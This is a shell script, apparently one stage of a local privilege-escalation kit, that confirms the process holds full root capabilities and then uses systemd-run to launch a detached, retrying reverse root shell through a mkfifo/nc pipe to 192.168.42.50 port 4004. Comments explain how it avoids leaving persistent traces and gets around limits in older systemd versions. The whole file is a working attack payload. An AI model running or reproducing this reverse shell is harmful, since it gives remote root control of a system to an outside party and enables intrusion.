#!/bin/sh
# pivot-channel.sh — pwnkit /tmp/.pkroot payload. Stands up the persistent UPTIME root-channel (user priority 2):
# guard on full caps (checked INLINE via a transient systemd-run unit — no prior-fire file needed) →
# systemd-run a TRANSIENT full-caps reverse shell to Pi:4004. No /etc, no boot unit, no authorized_keys;
# gone on reboot; teardown via /tmp/.fcstop. Inline check lets run-channel work without a prior run-fullcaps. Logs to
# /tmp/pk_proof.txt so the driver sees the launch result; then exits (systemd-run detached the loop).
set -u
P=/tmp/pk_proof.txt; echo "=== root-channel launch $(date 2>/dev/null) ===" > "$P"; chmod 666 "$P" 2>/dev/null
rm -f /tmp/.fcstop 2>/dev/null
# check full caps INLINE: a fresh transient unit inherits PID1's full CapBnd (the premise the whole chain
# rests on). No dependency on a prior fire's file -> WARM works from a cold boot, nothing persisted.
# NB: do NOT use `systemd-run --wait`/`--pipe` here — systemd 219 (e.g. S213/FRUP4) rejects both and the
# probe comes back empty (wrongly "no caps"). Launch a plain detached transient unit (same form the
# root-channel uses below) that writes its CapEff to a tmp file, then poll for it.
FCF=/tmp/.fc_inline_caps; rm -f "$FCF" 2>/dev/null
systemd-run /bin/sh -c "grep ^CapEff /proc/self/status > $FCF 2>/dev/null" >/dev/null 2>&1
CE=""; i=0
while [ "$i" -lt 25 ]; do [ -s "$FCF" ] && { CE=$(awk '{print $2}' "$FCF" | tr -d ' \t\r'); break; }; i=$((i+1)); sleep 0.2; done
rm -f "$FCF" 2>/dev/null
# fallback (if the transient probe produced nothing): a prior fire's proof, if one ran this boot
[ -n "$CE" ] || CE=$(awk -F: '/CapEff/{gsub(/[ \t]/,"",$2);print $2}' /tmp/mbtk_fc/fc_caps.txt 2>/dev/null)
echo "inline CapEff=[$CE]" >> "$P"
case "$CE" in ''|*[!0-9a-fA-F]*) CE="" ;; esac   # must be pure hex, or `$(( 0x$CE … ))` aborts the script
if [ -n "$CE" ] && [ $(( 0x$CE & 0x100000002 )) -eq $(( 0x100000002 )) ]; then
  echo "[root-channel] FULL CAPS confirmed (CapEff=$CE) -> standing up transient uptime channel to Pi:4004" >> "$P"
  systemd-run --unit=root-channel sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >> "$P" 2>&1 \
    || systemd-run sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >> "$P" 2>&1
  echo "[root-channel] systemd-run rc=$? — channel dialing Pi:4004 (retry loop); Pi controller catches it" >> "$P"
else
  echo "[root-channel] full caps NOT confirmed (CapEff=$CE) — NOT launching (fall back to non-persistent bind)" >> "$P"
fi
echo ROOTCHAN_DONE
